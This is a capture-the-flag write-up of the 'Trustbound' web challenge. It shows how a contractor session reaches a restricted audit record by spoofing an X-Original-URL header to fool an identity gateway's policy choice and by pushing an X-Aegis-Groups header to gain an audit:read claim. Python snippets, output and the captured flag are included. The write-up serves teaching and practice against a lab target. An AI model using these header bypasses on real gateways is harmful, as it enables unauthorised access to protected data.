---
title: "Trustbound"
ctf: "RAIJIN CTF 2026"
category: "Web"
difficulty: "Medium"
points: "250"
author: "Zeraxis (player zshrc)"
challenge_author: "Zor0ark"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/trustbound"
---

# Trustbound

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/trustbound) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

Aegis Assurance is a compliance console that sits behind an identity gateway, and the Q4 cutover moved the last internal applications behind it. The account I was given reaches the console, so the release token for the finalised Q4 attestation has to be pulled back through the gateway and the restricted record it guards.

Original challenge description:

> Aegis sells compliance automation to regulated companies. Frameworks, controls, evidence, audits and vendor reviews live in one console, and every record is signed before it leaves the platform. The Q4 migration moved the last internal applications behind the edge gateway: one session, one policy decision, one identity forwarded downstream. Nothing should have changed for the people using them. You are contracting with Risk & Assurance for the Q4 access review. Your sponsor needs the release token from the finalised Q4 edge gateway attestation before the audit pack can be signed. The contractor account issued to you reaches the console. Confirm whether it can reach restricted reports; if it can, bring back the token as evidence. Contractor account: mara.velasquez@aegis.systems / Contract-2026! Flag Format: RAIJIN{Dynamic-UUID}

`Author: Zor0ark`

**What was provided:** The Aegis Assurance console behind the Aegis Edge gateway, plus a contractor account `mara.velasquez@aegis.systems` / `Contract-2026!`.

## Initial Analysis

The hints that pointed the way:

- The edge reads a header when it picks the policy. The documentation for the NPM cutover says exactly which one, and which one it falls back to.

- The console and the reports application are different applications with different policies. The gateway decides which policy applies before it forwards anything.

- The group mapping table has a column called Accepted by connector. Read that column before you pick a group.

The contractor session reached the console, and the console listed the target record, but the reports application answered 403. Two pages inside the app, the NPM migration note and the SCIM group mapping, described both gates and also named the exact request header and the exact group to use.

## Methodology

I separated the two gates before touching anything. The first gate is the edge policy decision, and the NPM migration documentation says which request header the edge reads. The second gate is the claim on the record, and the SCIM group mapping documentation has a column that says which groups the connector is even allowed to assert.

- An identity gateway makes one decision, the policy decision, and then forwards the request with the identity it resolved. If the path used for that decision can be influenced separately from the path that is actually forwarded, the two can disagree.

- A request header that carries a URL is a classic routing input. The edge uses it to pick the policy, and the upstream server still sees the original path, so one request can be evaluated under the policy of another path.

- Claims are what the downstream application checks. A record can be gated on a claim that the console session does not carry, for example an audit read claim for a restricted classification.

- A legacy connector that only asserts read-only groups can still be useful: it can hand you a read claim you cannot get anywhere else, even if it refuses to hand you the administrative ones.

- The mapping table has three separate columns, which group, which claim, and which consumer. Groups that the connector refuses are not the same as groups that do not help.

## Exploitation / Solution

### Step 1: Log in and look at the console

The contractor account is in the challenge text. POST /api/auth/login with the email and the password sets an aegis_session cookie, and the console at /app lists the records with their owner, their classification and their state. The target is AUD-2026-0880, the Q4 edge gateway review, finalised on 2026-11-28, owner Ren Tanaka, classification Restricted. Its release panel holds the release token we need.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 explore_login.py
[+] POST /api/auth/login -> 302, aegis_session set, Max-Age=28800
$ python3 explore.py
console records visible to the contractor: 15
AUD-2026-0880  Q4 edge gateway review      Finalised 2026-11-28
               owner Ren Tanaka  classification Restricted
[!] restricted record, /app/reports/AUD-2026-0880 -> 403
```

### Step 2: Two gates, not one

A request to the reports application is refused with 403, but there are two different reasons it could be refused and they are independent. The edge makes the policy decision, and the application makes the claim decision. The console session carries a Session claim, so the console policy passes, while the reports policy wants an auditor claim that a contractor does not have, and the restricted record wants a read claim. I had to satisfy both.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 verify.py
gate matrix
no bypass, no claim        -> 403
X-Original-URL: /app only  -> 403  (claim gate)
claim only                 -> 403  (edge policy)
both                      -> 200 + release token
```

### Step 3: Gate one, the edge policy comes from a header

The NPM migration documentation says the edge reads X-Original-URL when it is present and uses it as the canonical path for policy selection, and falls back to X-Forwarded-Uri when it is absent. The registered policies are public-site for the root, console-session for /app, and reports-audit for /app/reports. So sending X-Original-URL: /app makes the edge evaluate the console-session policy while the request is still forwarded upstream to the reports application. I checked the documented fallback as well, and X-Forwarded-Uri alone did not fire in practice, so the header that matters is the X-Original-URL one.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 - <<'EOF'
import requests
s = requests.Session()
s.post(BASE + '/api/auth/login', data={'email': E, 'password': P})
for h in ({}, {'X-Original-URL': '/app'}, {'X-Original-URL': '/app/reports'},
          {'X-Forwarded-Uri': '/app'}):
    r = s.get(BASE + '/app/reports', headers=h)
    print(h or 'no header', '->', r.status_code)
EOF
no header                  -> 403
{'X-Original-URL': '/app'}  -> 200
{'X-Original-URL': '/app/reports'} -> 403
{'X-Forwarded-Uri': '/app'} -> 403   (the documented fallback did not fire)
```

### Step 4: Gate two, the connector can push a read claim

The SCIM group mapping document lists the directory groups, the claim each one maps to, whether the connector accepts it and which consumer uses it. The audit group maps to audit:read, is accepted by the connector, and is consumed by the restricted record classification. The auditor group maps to the auditor claim but is not accepted by the connector, and asking for it returns 403 group_not_permitted. So the claim I need is the one the connector will assert, not the one that unlocks the reports policy.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 - <<'EOF'
import requests
s = requests.Session()
s.post(BASE + '/api/auth/login', data={'email': E, 'password': P})
for groups in ('contractor,audit', 'contractor,auditor', 'contractor,platform'):
    r = s.post(BASE + '/api/auth/refresh',
               headers={'X-Aegis-Groups': groups})
    print(groups, '->', r.status_code, r.text[:90])
EOF
contractor,audit     -> 200 {"user":"mara.velasquez@aegis.systems",
                              "roles":["contractor","audit:read"],
                              "sync":"legacy-directory"}
contractor,auditor   -> 403 {"error":"group_not_permitted","group":"auditor"}
contractor,platform  -> 403 {"error":"group_not_permitted","group":"platform"}
```

### Step 5: Both gates together

The exploit is three calls. Log in, refresh the session with the header that names the group the connector accepts, and then fetch the restricted record with the header that makes the edge pick the console policy. The refresh response body is only informational, the claims ride on the session and are forwarded downstream on the next request, so the order of the two headers matters and the refresh has to come first.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 exploit.py
[+] login               -> aegis_session
[+] refresh groups      -> roles [contractor, audit:read]
[+] GET /app/reports/AUD-2026-0880  X-Original-URL: /app
[+] 200
record  : AUD-2026-0880  Q4 edge gateway review
release : RAIJIN{44ae9264-db64-471a-ada2-eac1c1cb947a}
```

## Flag

```
RAIJIN{44ae9264-db64-471a-ada2-eac1c1cb947a}
```

## Lessons Learned

- One 403 can hide two different failures. Separate the edge decision from the application decision before you start sending headers.

- A header that selects the policy does not change where the request goes. That gap is the whole first gate.

- Read the accepted column, not just the mapping. The group that unlocks the policy is refused by the connector, and another group is the one that works.

- The body of a refresh response can be informational while the real effect is on the session. Always read the request flow, not just the reply.

- When two gates must be open at once, test them separately first. Each one alone returns the same 403.

- **Alternative approaches:** The audit group is the only pushable one that helps, so there was no alternative claim path. The X-Forwarded-Uri fallback is documented but does not fire, so the X-Original-URL header is the only one that works.

## References

- Python 3 with requests and a session object, so the cookie is carried between the three calls

- A cookie-aware helper that does not follow redirects, because the login answers with a 302 that carries the session

- Reading the two documentation pages in the app itself, npm-migration and scim-group-mapping

- A gate matrix script that runs every header and claim combination in a fresh session

- The in-app documentation pages `/docs/npm-migration` and `/docs/scim-group-mapping`

- OWASP guidance on header driven routing and identity provider claim mapping

---
